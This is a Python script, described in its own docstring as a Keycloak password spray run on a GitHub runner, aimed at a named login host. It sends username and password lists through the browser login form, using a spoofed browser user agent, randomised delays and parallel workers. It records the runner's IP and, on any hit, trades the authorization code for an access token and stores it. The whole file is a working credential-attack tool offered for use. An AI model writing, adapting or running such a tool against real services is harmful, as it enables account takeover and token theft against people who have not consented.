#!/usr/bin/env python3
"""Keycloak browser-flow password spray executed on the GitHub runner.
Reads jobs.json (mode=kc_spray), writes result.json + results/<batch>.json + latest_done.json.
"""
import json, os, re, html, subprocess, sys, time, random, threading, queue, secrets, hashlib, base64, urllib.parse, datetime
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://login.blob.team'
def now(): return datetime.datetime.now(datetime.timezone.utc).strftime('%Y-%m-%dT%H:%M:%SZ')
def curl(args, timeout=30):
    a=['curl','-sS','-k','-m',str(timeout),'-A',UA,'--compressed']+args
    p=subprocess.run(a, capture_output=True, text=True)
    return p.stdout, p.stderr
def get_action(body):
    m=re.search(r'<form[^>]+action="([^"]+)"', body)
    return html.unescape(m.group(1)) if m else ''
def err_text(body):
    m=re.search(r'kc-feedback-text[^>]*>([^<]+)', body) or re.search(r'class="[^"]*alert-error[^"]*"[^>]*>([^<]+)', body)
    return html.unescape(m.group(1)).strip()[:120] if m else ''
def bootstrap(jar, realm, client_id, redirect_uri, pkce, verifier):
    st='bp'+secrets.token_hex(6)
    q={'client_id':client_id,'redirect_uri':redirect_uri,'response_type':'code','scope':'openid profile email','state':st}
    if pkce:
        chal=base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).decode().rstrip('=')
        q['code_challenge']=chal; q['code_challenge_method']='S256'
    url=f"{BASE}/realms/{realm}/protocol/openid-connect/auth?"+urllib.parse.urlencode(q)
    out,err=curl(['-c',jar,'-o','-',url])
    return get_action(out)
def main():
    cfg=json.load(open(os.environ.get('JOBS_FILE','jobs.json')))
    batch=cfg.get('batch') or os.environ.get('BATCH','default')
    realm=cfg.get('realm','master'); client_id=cfg['client_id']; redirect_uri=cfg['redirect_uri']
    pkce=bool(cfg.get('pkce')); sleep_rng=cfg.get('sleep',[2.0,4.5]); conc=int(cfg.get('concurrency',4))
    plan=cfg.get('plan',[])
    ip=''
    try:
        ip=curl(['-sS','-m','10','https://api.ipify.org'])[0].strip()
    except Exception: pass
    stop=threading.Event(); lock=threading.Lock(); results=[]; q=queue.Queue()
    for item in plan: q.put(item)
    def worker():
        while not stop.is_set():
            try: user, words = q.get_nowait()
            except queue.Empty: return
            slug=re.sub(r'[^a-z0-9]+','_',user.lower())
            jar=f'/tmp/.kcjar_{slug}_{os.getpid()}.txt'; hdr=f'/tmp/.kchdr_{slug}_{os.getpid()}'; bodyf=f'/tmp/.kcbody_{slug}_{os.getpid()}'
            verifier=secrets.token_urlsafe(64)[:96] if pkce else ''
            action=''; att=[]; hit=None
            for i,pw in enumerate(words):
                if stop.is_set(): break
                code='000'; loc=''; er=''
                for t in range(2):
                    if not action:
                        action=bootstrap(jar, realm, client_id, redirect_uri, pkce, verifier)
                        if not action: time.sleep(2); continue
                    out,err=curl(['-b',jar,'-c',jar,'-D',hdr,'-o',bodyf,'-w','%{http_code}',action,
                                  '--data-urlencode',f'username={user}','--data-urlencode',f'password={pw}','--data-urlencode','credentialId='])
                    code=out.strip()[-3:]
                    try: h=open(hdr,encoding='utf-8',errors='replace').read()
                    except Exception: h=''
                    loc=''
                    for line in h.splitlines():
                        if line.lower().startswith('location:'): loc=line.split(':',1)[1].strip()
                    try: b=open(bodyf,encoding='utf-8',errors='replace').read()
                    except Exception: b=''
                    if code=='302':
                        if 'code=' in loc:
                            hit={'user':user,'password':pw,'location':loc}; er='CODE_OK'
                        else:
                            er='302:'+loc[:80]
                        action=''
                        break
                    if code=='200':
                        na=get_action(b); er=err_text(b)
                        action=na if na else ''
                        break
                    action=''; time.sleep(2)
                att.append({'i':i+1,'pw':pw,'http':code,'err':er,'ts':now()})
                if hit: break
                time.sleep(random.uniform(*sleep_rng))
            rec={'user':user,'attempts':att,'hit':hit,'n':len(att)}
            with lock:
                results.append(rec)
                print(f"[{now()}] DONE {user} n={len(att)} hit={'Y' if hit else 'n'}", flush=True)
            if hit:
                # exchange code now (first hit wins; record token)
                try:
                    cd=urllib.parse.parse_qs(urllib.parse.urlparse(hit['location']).query).get('code',[''])[0]
                    form=[('grant_type','authorization_code'),('client_id',client_id),('code',cd),('redirect_uri',redirect_uri)]
                    if pkce: form.append(('code_verifier',verifier))
                    args=['-X','POST',f'{BASE}/realms/{realm}/protocol/openid-connect/token','-H','Content-Type: application/x-www-form-urlencoded']
                    for k,v in form: args+=['--data-urlencode',f'{k}={v}']
                    out,err=curl(args+['-w','\n%{http_code}'])
                    tb,_,st=out.rpartition('\n')
                    hit['token_http']=st.strip(); hit['token']=tb[:4000]
                    print(f"[{now()}] HIT {user} token_http={st.strip()} {tb[:200]}", flush=True)
                except Exception as e:
                    hit['token_err']=str(e)
                stop.set()
    ths=[threading.Thread(target=worker,daemon=True) for _ in range(min(conc, max(1,len(plan))))]
    for t in ths: t.start()
    for t in ths: t.join()
    hits=[r for r in results if r.get('hit')]
    res={'batch':batch,'mode':'kc_spray','runner_ip':ip,'ts':int(time.time()),'realm':realm,'client_id':client_id,'count':sum(r['n'] for r in results),'hits':hits,'results':results}
    os.makedirs('results',exist_ok=True)
    open('result.json','w').write(json.dumps(res, ensure_ascii=False))
    open(os.path.join('results', batch+'.json'),'w').write(json.dumps(res, ensure_ascii=False))
    open('latest_done.json','w').write(json.dumps({'batch':batch,'ts':res['ts'],'runner_ip':ip,'count':res['count'],'hits':len(hits)}))
    print(f"DONE batch={batch} ip={ip} attempts={res['count']} hits={len(hits)}")
if __name__=='__main__': main()
